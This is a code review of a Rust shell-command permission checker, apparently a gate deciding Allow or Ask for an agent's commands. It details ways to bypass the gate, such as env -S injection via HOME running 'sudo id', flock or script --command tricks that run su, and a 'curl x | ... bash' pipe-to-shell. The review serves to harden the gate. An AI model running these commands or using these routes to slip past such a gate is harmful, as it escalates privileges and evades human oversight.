# issue109-nested-env review, round 3 (Neon)

## Verdict
**request changes** — two concrete bypasses remain where an always-blocked command gets **Allow under Full Access**: one in `known_folders` (parameter substitution with `/`, zsh `print -rv`, and prefix redirects/wrapper options before `.`), and one in `read_env_argv` where the round-2 "one rule" is bypassed on `--command=…` behind a wrapper's moving variable (`flock`/`script`).

- **On `UNKNOWN_COMMAND_ASKS`:** with `false`, nothing is weaker than on `dev` (`check_as_before` runs unchanged first and `check_env_texts` only adds hits and asks).
- **Not a finding (D-P003):** `env -S '/opt/${V}/bin/a /usr/${W}/bin/b ${CMD} id'` and `env -S '-u ${NAME} node src/${DIR}/x.js ${CMD} id'` get Allow in `Unset` even with `doubt == true` and `UNKNOWN_COMMAND_ASKS = true` (despite the comment on `unknown_command_asks` saying `Unset` only exempts a word behind *one* variable), because `dev` already allows `env /opt/$V/bin/a /usr/$W/bin/b $CMD id` without `env -S`.

## Findings

### 1. `known_folders` misses `${X/pat/rep}=…`, zsh clustered `print -rv`, and redirects/options before `.`, allowing `-S` injection through `${HOME}` (Allow under Full Access)
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3550-L3571) (`known_folders`)
- **Cases (each sets `HOME='-Ssudo id #'`, so `env -S '${HOME}/x'` parses `-Ssudo id #/x` as `-S` and executes **`sudo id`** on GNU, FreeBSD, and Apple `env` — whereas without `env -S`, `"$HOME/x"` fails to exec `-Ssudo id #/x` — yet all get **Allow under Full Access**):**
  1. **Parameter substitution with `/` on the LHS of `=` (bash & zsh, no external file):**
     - `X=HOxME; export ${X/x/}='-Ssudo id #'; env -S '${HOME}/x'`
     - (likewise `declare`, `typeset`, `local`, `readonly`, or `env ${X/x/}='-Ssudo id #' env -S '${HOME}/x'`).
     - **Trace:** `plain` has `w = "${X/x/}=-Ssudo"`. `w.split_once('=')` returns `Some(("${X/x/}", "-Ssudo"))`; because `"${X/x/}"` contains `'/'`, `!name.contains('/')` is `false` (and `names` is only checked in the `None` arm). `known_folders` returns `[true, true]`, so `split_env_text` leaves `${HOME}` unmarked -> **Allow under Full Access**.
  2. **Zsh clustered `print -rv` (macOS's default shell, no external file):**
     - `X=HO; print -rv ${X}ME '-Ssudo id #'; env -S '${HOME}/x'`
     - `X=HO; print -rv${X}ME '-Ssudo id #'; env -S '${HOME}/x'`
     - **Trace:** `prints` is `true`, `w = "-rv"` sets `last = "-rv"`, so on `w = "${X}ME"` both `last == "-v"` and `prints && w.starts_with("-v")` are `false`; on attached `"-rv${X}ME"`, `w.starts_with("-v")` is `false`. `known_folders` returns `[true, true]` -> **Allow under Full Access**.
  3. **Prefix redirect or wrapper option before `.` (sh, bash, zsh):**
     - `</dev/null . /tmp/s; env -S '${HOME}/x'` (also `2>/dev/null . /tmp/s; env -S '${HOME}/x'`)
     - `command -p . /tmp/s; env -S '${HOME}/x'` (also `command -- . /tmp/s; …`, `builtin -- . /tmp/s; …`, `time -p . /tmp/s; …`)
     - **Trace:** `command.split([' ', '\t', '<', '>'])` visits `w = "/dev/null"` (or `"2"`, `"-p"`, `"--"`), which is non-empty, contains no `'='`, and is not in `unwraps`, clearing `first = false`. When `w = "."` arrives, `first && name == "."` is `false` -> **Allow under Full Access**.
- **Fix:**
  - In `Some((name, _))`: only exempt a `'/'` before any expansion (`!name.split(['$', '`', '{']).next().unwrap_or("").contains('/')`), or whenever `names` is `true`. That keeps `https://$H/?a=b` exempt while catching `${X/x/}=…`.
  - For `prints`: check any short-option cluster (`w.starts_with('-') && !w.starts_with("--")`) containing `'v'` — if characters follow `'v'` in `w`, test `built` on that tail (`-v${X}ME`, `-rv${X}ME`); if `w` ends in `'v'`, test `built` on the next word (`-v ${X}ME`, `-rv ${X}ME`).
  - For `first` and `.`: don't clear `first` on options (`name.starts_with('-')`) or prefix redirects (`</dev/null`, `< /dev/null`, `2>/dev/null`) before the command word (split on `[' ', '\t']`, skip standalone/leading redirect tokens while `first` is true, and strip any trailing `<`/`>` redirect from `name` so `eval</dev/null` and `.</dev/null` still match).

### 2. `read_env_argv` skips `--command=…` (and prefixes `--c=…`..`--com=…`) behind a wrapper's moving variable and strips the variable from inside the word (Allow under Full Access)
- **Where:** [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3994-L4006) (`read_env_argv`)
- **Cases (util-linux `flock` and `script`, with `NOPE` unset and `U=u` or `A=a`):**
  - `env -S 'flock -w ${NOPE} 1 l --command=s${U}'` (runs `flock -w 1 l --command=su` -> `sh -c su`, `privilege-escalation`)
  - `env -S 'script -o ${NOPE} 0 f --command=s${U}'` (runs `su`, `privilege-escalation`)
  - `curl x | env -S 'flock -w ${NOPE} 1 l --command=b${A}sh'` (runs `curl x | flock -w 1 l --command=bash`, `pipe-to-shell`)
  - Also with unique abbreviations (`--c=s${U}`, `--com=s${U}`), and with `UNKNOWN_COMMAND_ASKS = true` on `env -S 'flock -w ${NOPE} 1 l --command=${CMD}'`.
- **Trace (`env -S 'flock -w ${NOPE} 1 l --command=s${U}'`):**
  - Without `${NOPE}`, `env -S 'flock -w 1 l --command=s${U}'` **Asks** (`Ask:Exhausted`), because `unwrap_checked_at` rewrites `flock … --command=s${U}` to `["sh", "-c", "s${U}"]`, making `!words.ends_with(&eff)` true (`opaque = true`).
  - With `-w ${NOPE} 1`:
    - `AsBefore` consumes `${NOPE}` under `-w`, takes `1` as `FILE`, and stops at `l` -> **Allow**.
    - `Kept` passes `-w ${NOPE} 1 l`, stops at `--command=s${U}` (`Opt::Shell` returns `None`), and gets `unwrap_checked_at(&words) = ["l", "--command=s${U}"]` (`command = 5`, `words.ends_with(&eff) == true`). With `first = Some(3)` (`${NOPE}`), line 3996 checks `!is_option(w) && unknown_command_asks(w, false)` and skips `--command=s${U}` because `is_option` is `true`. Line 4003 then runs `show_vars(..., true, m)`, **stripping `${U}` from inside `--command=s${U}`** to `"--command=s"` in `entry`, which `unknown_words_could_be_dangerous` passes as harmless -> `opaque = false`.
    - `Unset` computes the same `entry` (`opaque = false`) and keeps `--command=s${U}` unchanged in `kept` (`k = 6 > read_to = 5`), unwrapping to `sh -c "s${U}"` -> **Allow under Full Access** (adding `${NOPE}` weakens `Ask:Exhausted` to `Allow`).
- **Fix:** At [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3994-L3996), also apply `unknown_command_asks(val, false)` to `val` when `w` is an option `opt=val` whose `opt` is a prefix of `"--command"` (`opt.starts_with("--") && opt.len() >= 3 && "--command".starts_with(opt)`), or keep variables unstripped in `entry` for such options.

## Already on dev
- `env -i tar -cf/dev/sda x`, `env A=1 tar -cf/dev/sda x`, `eval 'tar -cf/dev/sda x'`, substituted options (`env "$(echo -S)" 'sudo id'`), and user Deny rules on commands nested inside `env -S`: unchanged from `dev` and documented in the handoff.

## Checked and fine
- **Round 2 findings fixed:**
  - **Finding 1 (embedded variables behind `by_moves` / `Unset`):** Fixed cleanly via `unknown_command_asks(&w, unset)` in `read_env_options` ([shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4400)) and `text!()` ([shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4324-L4329)); the four extra gaps from the handoff (later `-S` with a variable, second `env` carrying `moved`, wrapper numbers cleared under `unset && moved`, and command-place variable behind a wrapper) are all properly fixed.
  - **Finding 2 (`--unset`/`--chdir`/`--argv0` in `doubt`):** Fixed at [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4458-L4462).
  - **Finding 3 (variables stripped behind wrappers like `xargs -I`):** Fixed for non-option words via [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L3994-L3996) (only `--command=…` remains, Finding 2 above).
  - **Finding 4 (leading whitespace in `may_be_number`):** Fixed for all C `isspace` (`' ' | '\t'..='\r'`) at [shell.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/shell.rs#L4096).
  - **Finding 6 (non-`env` budget regression):** Fixed cleanly in [mod.rs](../../../crates/atrium-core/src/policy/v4/evaluate/dev/mod.rs#L385-L403) — `look` uses its own budget, returns `Ok(())` without charging `m` when no unit triggers `env_reads_more`, and charges `look`'s cost to `second` when any unit does; verified by `i109_a_line_without_env_costs_what_it_did`.
- **First reading, `env_reads_more`, budget & reserve, early ends:** `check_as_before` matches `origin/dev` line by line; `env_reads_more` covers all units (including `sh -c`, `eval`, `script -c`, `flock -c`, `find -exec`, `$(…)`, `<(…)`, heredocs, and pipes); `budget_beside_the_rules` preserves half of `m` and target-append headroom for P3; Step 7 of `check_in_steps` runs after Steps 1–6; `unwrap_reading_steps` notes `MAX_WRAPPERS = 12` and `MAX_CHOICES = 4`.
- **Tests, handoff, owned paths:** `i48_steps_are_noted_only_when_one_is_left_out` still verifies both the lexer's 64/65 `Steps::left_out` boundary and the gate's 64/65 Allow-to-Ask transition; `a_denied_line_stays_denied_when_the_budget_ends` now proves budget exhaustion (`ASK` on `rm -rf`) and exercises Step 7 (`RM` on `rm -rf /`); tests are deterministic, unit-based, and leak-free; only owned paths changed (`deny.rs` leaves `grep` untouched and `adversarial_m1_18.rs` touches only the two allowed rows).
